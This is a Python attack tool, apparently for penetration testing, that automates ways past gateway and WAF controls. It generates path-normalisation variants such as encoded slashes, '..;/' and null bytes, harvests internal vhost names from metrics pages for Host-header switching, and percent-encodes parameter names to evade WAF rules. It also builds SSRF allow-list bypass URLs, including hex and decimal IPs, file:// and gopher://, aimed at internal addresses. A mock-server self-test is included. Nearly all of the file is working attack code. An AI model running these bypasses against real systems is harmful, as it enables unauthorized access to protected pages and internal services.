#!/usr/bin/env python3
"""routebypass.py —— 网关/后端"解析不一致"绕过面（路径、vhost、参数名、URL 允许列表）

【触发条件（只看观察到的形状）】
  · 有前置网关/WAF：同一路径直连 403，但"改一个分隔符"就 200；
  · `Host: <默认>` 只看到登录页，旁边侧车/指标页暴露了别的 vhost 名；
  · WAF 按**参数名字面**拦（`q=` 被拦），后端却按解码后的名字取参数；
  · SSRF/回调类接口只做字符串允许列表（禁 `127.0.0.1`，但 `0x7f000001` 能过）。

【核心判据】
  · 403/404 不是结论，是**两套解析器**：网关按 `/` 分段、后端把 `%5c`、`%2f`、
    `..;/`、`//` 都归一化成 `/`；网关不认的写法后端认，就是绕过。
  · 绕过必须**以内容差异为证**（新出现的正文/长度/title），不能只看状态码：
    200 的空壳和 403 一样是失败；反过来 302 到内页也可能是成功。
  · vhost 名从**旁路**来：指标页 labels（vhost/service/target/upstream）、
    错误页、证书 SAN、源码默认值。先抓指标再猜域名，命中率高一个数量级。
  · 参数名编码只在"双值差分"成立时才算通：同名字段发两个值、响应不同 = 后端读了。

用法:
  routebypass.py path --url 'http://h/admin/employees' --public /login [--needle 'employee']
  routebypass.py host --url http://h/ --metrics http://h:9100/metrics [--needle 'admin']
  routebypass.py param --url 'http://h/search?q=hello' --field q --value 'hello'
  routebypass.py url --target 127.0.0.1:8080 [--param url] [--check 'http://h/fetch?url={P}']
  routebypass.py --selftest
退出码: 0 找到绕过 / 3 未找到（打印已试变体与基线证据）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import hashlib
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def fetch(url: str, headers: dict | None = None, timeout: int = 15) -> tuple[int, bytes, dict]:
    req = urllib.request.Request(url, headers={"User-Agent": "routebypass/1",
                                               **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(), dict(e.headers or {})
        except Exception:  # noqa: BLE001
            return e.code, b"", {}
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode(), {}


def sig(status: int, body: bytes) -> str:
    return f"{status}:{len(body)}:{hashlib.sha1(body).hexdigest()[:8]}"


def title(body: bytes) -> str:
    m = re.search(rb"<title[^>]*>(.*?)</title>", body, re.I | re.S)
    return m.group(1).decode("utf-8", "replace").strip()[:60] if m else ""


# ---------------------------------------------------------------- 路径归一化
def path_variants(path: str) -> list[tuple[str, str]]:
    out: list[tuple[str, str]] = []

    def add(p, name):
        if p not in [x[0] for x in out]:
            out.append((p, name))

    # 分隔符替换：网关按 '/' 分段，后端可能把反斜杠/编码斜杠也当分隔符
    segs = [s for s in path.split("/") if s]
    if not segs:
        return out
    for enc, nm in (("%5c", "backslash"), ("%2f", "encoded-slash"),
                    ("%252f", "double-encoded-slash"), ("%ef%bc%8f", "fullwidth-slash")):
        add("/" + enc.join(segs), nm)
    add("/" + "/./".join(segs), "dot-segment")
    add("/" + "//".join(segs), "double-slash")
    if segs:
        for inj, nm in ((";", "semicolon-param"), ("%00", "null-byte"),
                        ("%20", "trailing-space"), (".", "trailing-dot")):
            add("/" + "/".join([segs[0] + inj] + segs[1:]), nm + "-firstseg")
        add("/" + "/".join(segs[:-1] + [segs[-1] + inj]), nm + "-lastseg")
    # 路径尾部技巧（有的网关不做归一化，后端会）
    for suf, nm in (("/.", "trailing-dot"), ("/", "trailing-slash"),
                    ("%20", "trailing-space"), (";", "trailing-semicolon"),
                    ("..;/", "dotdot-semicolon"), ("/..;/", "slash-dotdot-semicolon")):
        add(path + suf, nm)
    return out


def cmd_path(a) -> int:
    base = urllib.parse.urlsplit(a.url)
    headers = _headers(a.header)
    st0, b0, _ = fetch(a.url, headers)
    print(f"[base] {a.url} → {st0} {len(b0)}B title={title(b0)!r}")
    pub_sig = None
    if a.public:
        pu = urllib.parse.urlunsplit((base.scheme, base.netloc, a.public, "", ""))
        stp, bp, _ = fetch(pu, headers)
        pub_sig = sig(stp, bp)
        print(f"[public] {a.public} → {stp} {len(bp)}B")

    hits = []
    for p, name in path_variants(base.path):
        u = urllib.parse.urlunsplit((base.scheme, base.netloc, p, base.query, ""))
        st, body, _ = fetch(u, headers)
        s = sig(st, body)
        needle_ok = (a.needle.encode() in body) if a.needle else True
        new_content = s != sig(st0, b0) and s != pub_sig and st == 200 and len(body) > 0
        if new_content and needle_ok:
            print(f"  [HIT] {name:<22} {p}  {st} {len(body)}B title={title(body)!r}")
            hits.append((name, p, body))
        else:
            print(f"  [---] {name:<22} {p}  {st} {len(body)}B")
    if hits:
        name, p, body = hits[0]
        print(f"\n[HIT] 网关/后端归一化不一致：{name} → {p}")
        print(f"  {body[:a.preview].decode('utf-8', 'replace')}")
        print("[next] 把该写法套到其它受保护路径；如果只是网关黑名单，通常整片路径都通。")
        return 0
    print("\n[miss] 全部变体与基线/公开页同指纹。下一步：\n"
          "  · 换分隔符（`%5c`/`%2f`/`..;/`）外，再试 **大小写** 与 **双重编码**；\n"
          "  · 确认 `--needle` 选的是受保护内容里独有的词，而不是通用词；\n"
          "  · 可能鉴权在业务层而非网关（换 method_matrix / header_identity）。")
    return 3


# ---------------------------------------------------------------- vhost
def metrics_vhosts(text: str) -> list[str]:
    cands = set()
    for m in re.finditer(r'(?:vhost|host|server_name|upstream|service|target|instance)'
                         r'\s*=\s*"([A-Za-z0-9._\-]{3,80})"', text):
        cands.add(m.group(1))
    for m in re.finditer(r'"([a-z0-9\-]+\.(?:internal|local|svc|corp|lan)[a-z0-9.\-]*)"', text):
        cands.add(m.group(1))
    return sorted(c for c in cands if not c[0].isdigit())


def cmd_host(a) -> int:
    headers_base = _headers(a.header)
    st0, b0, _ = fetch(a.url, headers_base)
    print(f"[base] Host=default → {st0} {len(b0)}B title={title(b0)!r}")
    cands = [h.strip() for h in (a.hosts or "").split(",") if h.strip()]
    if a.metrics:
        stm, bm, _ = fetch(a.metrics, headers_base)
        print(f"[metrics] {a.metrics} → {stm}, {len(bm)}B")
        auto = metrics_vhosts(bm.decode("utf-8", "replace"))
        print(f"[metrics] 提取 vhost 候选 {len(auto)}: {auto[:10]}")
        cands += auto
    hits = []
    for h in dict.fromkeys(cands):
        st, body, _ = fetch(a.url, {**headers_base, "Host": h})
        needle_ok = (a.needle.encode() in body) if a.needle else True
        if st == 200 and sig(st, body) != sig(st0, b0) and needle_ok:
            print(f"  [HIT] Host: {h:<34} {st} {len(body)}B title={title(body)!r}")
            hits.append((h, body))
        else:
            print(f"  [---] Host: {h:<34} {st} {len(body)}B title={title(body)!r}")
    if hits:
        h, body = hits[0]
        print(f"\n[HIT] vhost 切换成功：Host: {h}")
        print(body[:a.preview].decode("utf-8", "replace"))
        print("[next] 该 vhost 下重扫路径/接口（同一个 IP，不同站点=不同授权面）。")
        return 0
    print("\n[miss] 没找到能换出内容的 vhost。下一步：先抓指标/错误页/证书 SAN 拿真名，"
          "再试大小写与 www/内网后缀。")
    return 3


# ---------------------------------------------------------------- 参数名
def name_variants(field: str) -> list[tuple[str, str]]:
    out = [(field, "plain"), (field.upper(), "upper"), (field + " ", "trailing-space")]
    # 逐字符百分号编码（WAF 按字面匹配时最有效）
    out.append(("".join(f"%{ord(c):02x}" for c in field), "all-encoded"))
    out.append((urllib.parse.quote(field), "quoted"))
    out.append((field + "[]", "array"))
    out.append((field + "%00", "null-suffix"))
    out.append((field.replace("_", "%5f"), "underscore-encoded"))
    return out


def cmd_param(a) -> int:
    headers_ = _headers(a.header)
    # 基线：正确字段名
    st_ok, b_ok, _ = fetch(a.url, headers_)
    # control：错字段名（同值）
    wrong = "zzz_" + a.field
    u_ctrl = _with_query(_drop_query(a.url, a.field), {wrong: a.value})
    st_c, b_c, _ = fetch(u_ctrl, headers_)
    ok_sig, ctrl_sig = sig(st_ok, b_ok), sig(st_c, b_c)
    print(f"[base] {a.field}={a.value} → {ok_sig}")
    print(f"[ctrl] {wrong}={a.value} → {ctrl_sig}")
    honored = []
    for name, nm in name_variants(a.field):
        u = _with_query(_drop_query(a.url, a.field), {name: a.value})
        st, body, _ = fetch(u, headers_)
        s = sig(st, body)
        # 与"正确字段"一致且与"错误字段"不同 = 后端读到了这个字段名
        good = (s == ok_sig) and (s != ctrl_sig)
        print(f"  [{'HIT' if good else '---'}] {nm:<18} {name:<24} {s}")
        if good:
            honored.append((name, nm))
    if honored:
        print(f"\n[HIT] 可用参数名写法: {honored[0][1]} → {honored[0][0]}")
        print("[next] 用这个写法把注入/遍历载荷再发一遍（WAF 只认字面名字）。")
        return 0
    print("\n[miss] 编码后的名字与 control 同指纹：后端可能只认原始名字，"
          "或该参数本来就没被读取（先看 base 与 ctrl 是否同指纹）。")
    return 3


def _drop_query(url: str, field: str) -> str:
    sp = urllib.parse.urlsplit(url)
    items = [(k, v) for k, v in urllib.parse.parse_qsl(sp.query, keep_blank_values=True)
             if k != field]
    return urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path,
                                    urllib.parse.urlencode(items), ""))


def _with_query(url: str, params: dict) -> str:
    sp = urllib.parse.urlsplit(url)
    q = dict(urllib.parse.parse_qsl(sp.query, keep_blank_values=True))
    q.update(params)
    return urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path,
                                    urllib.parse.urlencode(q), ""))


# ---------------------------------------------------------------- URL 允许列表
def url_variants(target: str, scheme: str) -> list[tuple[str, str]]:
    host, _, port = target.partition(":")
    port = port or ("443" if scheme in ("https", "ldaps") else "80")
    out = [(f"{scheme}://{host}:{port}/", "plain")]
    # IP 编码
    try:
        import ipaddress
        ip = ipaddress.ip_address(host)
        if ip.version == 4:
            n = int(ip)
            out += [
                (f"{scheme}://{n}:{port}/", "decimal-ip"),
                (f"{scheme}://0x{n:x}:{port}/", "hex-ip"),
                (f"{scheme}://0{n:o}:{port}/", "octal-ip"),
                (f"{scheme}://{ip.exploded}:{port}/", "dotted"),
                (f"{scheme}://[::ffff:{ip.exploded}]:{port}/", "ipv6-mapped"),
            ]
    except Exception:  # noqa: BLE001
        pass
    out += [
        (f"{scheme}://{target}/", "no-scheme-port"),
        (f"{scheme}://{host}.{port}/", "trailing-dot"),
        (f"{scheme}://{host}:{port}@127.0.0.1/", "userinfo"),
        (f"{scheme.upper()}://{host}:{port}/", "upper-scheme"),
        (f"{scheme}://{host}:{port}/#@x", "fragment"),
        (f"{scheme}://{host}:{port}/%2f..%2f", "path-normalize"),
        (f"file:///{host}", "file-scheme"),
    ]
    if scheme == "ldap":
        out.append((f"ldaps://{host}:636/", "scheme-upgrade"))
    if scheme == "http":
        out.append((f"https://{host}:443/", "scheme-upgrade"))
        out.append((f"gopher://{host}:{port}/_x", "gopher"))
    return out


def cmd_url(a) -> int:
    headers_ = _headers(a.header)
    print(f"[target] {a.target} (scheme={a.scheme})")
    variants = url_variants(a.target, a.scheme)
    for v, name in variants:
        print(f"  [{name:<16}] {v}")
    if a.check:
        bst, bb, _ = fetch(a.check.replace("{P}", urllib.parse.quote(variants[0][0], safe="")),
                           headers_)
        print(f"\n[baseline] {variants[0][0]} → {bst} {len(bb)}B")
        for v, name in variants[1:]:
            st, body, _ = fetch(a.check.replace("{P}", urllib.parse.quote(v, safe="")), headers_)
            diff = sig(st, body) != sig(bst, bb)
            print(f"  [{'DIFF' if diff else 'same'}] {name:<16} {st} {len(body)}B")
    print("\n[next] 允许列表是字符串比较时，先试 decimal/hex IP 与 ldaps scheme；"
          "目标会回连时配合 tools/oob/listen.py 抓实际请求。")
    return 0


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            raw = self.path
            host = self.headers.get("Host", "")
            # vhost
            if host == "internal.example":
                return self._send(200, b"<title>Ops</title>employee payroll")
            if raw.startswith("/metrics"):
                return self._send(200, b'up{service="api",vhost="internal.example"} 1\n')
            # 网关：字面 /admin/ 拒绝
            if "/admin/" in raw:
                return self._send(403, b"gateway deny")
            # 后端归一化
            norm = raw.replace("%5c", "/").replace("%2f", "/").replace("%2F", "/")
            if norm.startswith("/admin/employees"):
                return self._send(200, b"<title>Employees</title>employee list")
            if raw.startswith("/login") or raw == "/":
                return self._send(200, b"<title>Login</title>sign in")
            # 参数名：只认 q，且 %71 解码后等价
            if raw.startswith("/search"):
                q = urllib.parse.parse_qs(urllib.parse.urlparse(raw).query)
                val = (q.get("q") or q.get("%71") or [""])[0]
                if val == "hello":
                    return self._send(200, b"results for hello")
                return self._send(404, b"no")
            self._send(404, b"not found")

        def _send(self, st, body):
            self.send_response(st)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class A:
            url = f"{base}/admin/employees"
            public = "/login"
            needle = "employee"
            header = []
            preview = 300
            metrics = ""
            hosts = "internal.example"
        chk("path 绕过命中", cmd_path(A()) == 0)

        class A2(A):
            pass
        a2 = A2()
        a2.url = f"{base}/nothing/here"
        a2.public = "/login"
        a2.needle = "employee"
        chk("path 无不一致时不误报", cmd_path(a2) == 3)

        class Hc:
            url = f"{base}/"
            hosts = "nope.example"
            metrics = f"{base}/metrics"
            needle = "employee"
            header = []
            preview = 300
        chk("host 从指标自动提取并命中", cmd_host(Hc()) == 0)

        class P:
            url = f"{base}/search?q=hello"
            field = "q"
            value = "hello"
            header = []
        chk("param 编码名被后端接受", cmd_param(P()) == 0)

        class U:
            target = "127.0.0.1:8080"
            scheme = "http"
            param = "url"
            check = ""
            header = []
        chk("url 变体生成", cmd_url(U()) == 0)
        vs = [v for v, n in url_variants("127.0.0.1:8080", "http")]
        chk("包含 decimal/hex IP 变体", any("2130706433" in v for v in vs)
            and any("0x7f000001" in v for v in vs), str(vs[:4]))
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _headers(items) -> dict:
    h = {}
    for x in items or []:
        if ":" in x:
            k, v = x.split(":", 1)
            h[k.strip()] = v.strip()
    return h


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="网关/后端解析不一致绕过面")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("path")
    p.add_argument("--url", required=True)
    p.add_argument("--public", default="", help="公开页（对照，如 /login）")
    p.add_argument("--needle", default="", help="受保护内容里的独有词")
    p.add_argument("--header", action="append", default=[])
    p.add_argument("--preview", type=int, default=400)
    p.set_defaults(fn=cmd_path)
    p = sub.add_parser("host")
    p.add_argument("--url", required=True)
    p.add_argument("--hosts", default="")
    p.add_argument("--metrics", default="")
    p.add_argument("--needle", default="")
    p.add_argument("--header", action="append", default=[])
    p.add_argument("--preview", type=int, default=400)
    p.set_defaults(fn=cmd_host)
    p = sub.add_parser("param")
    p.add_argument("--url", required=True)
    p.add_argument("--field", required=True)
    p.add_argument("--value", required=True)
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_param)
    p = sub.add_parser("url")
    p.add_argument("--target", required=True, help="host:port")
    p.add_argument("--scheme", default="http")
    p.add_argument("--param", default="url")
    p.add_argument("--check", default="", help="含 {P} 的接口，实测哪个变体被接受")
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_url)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
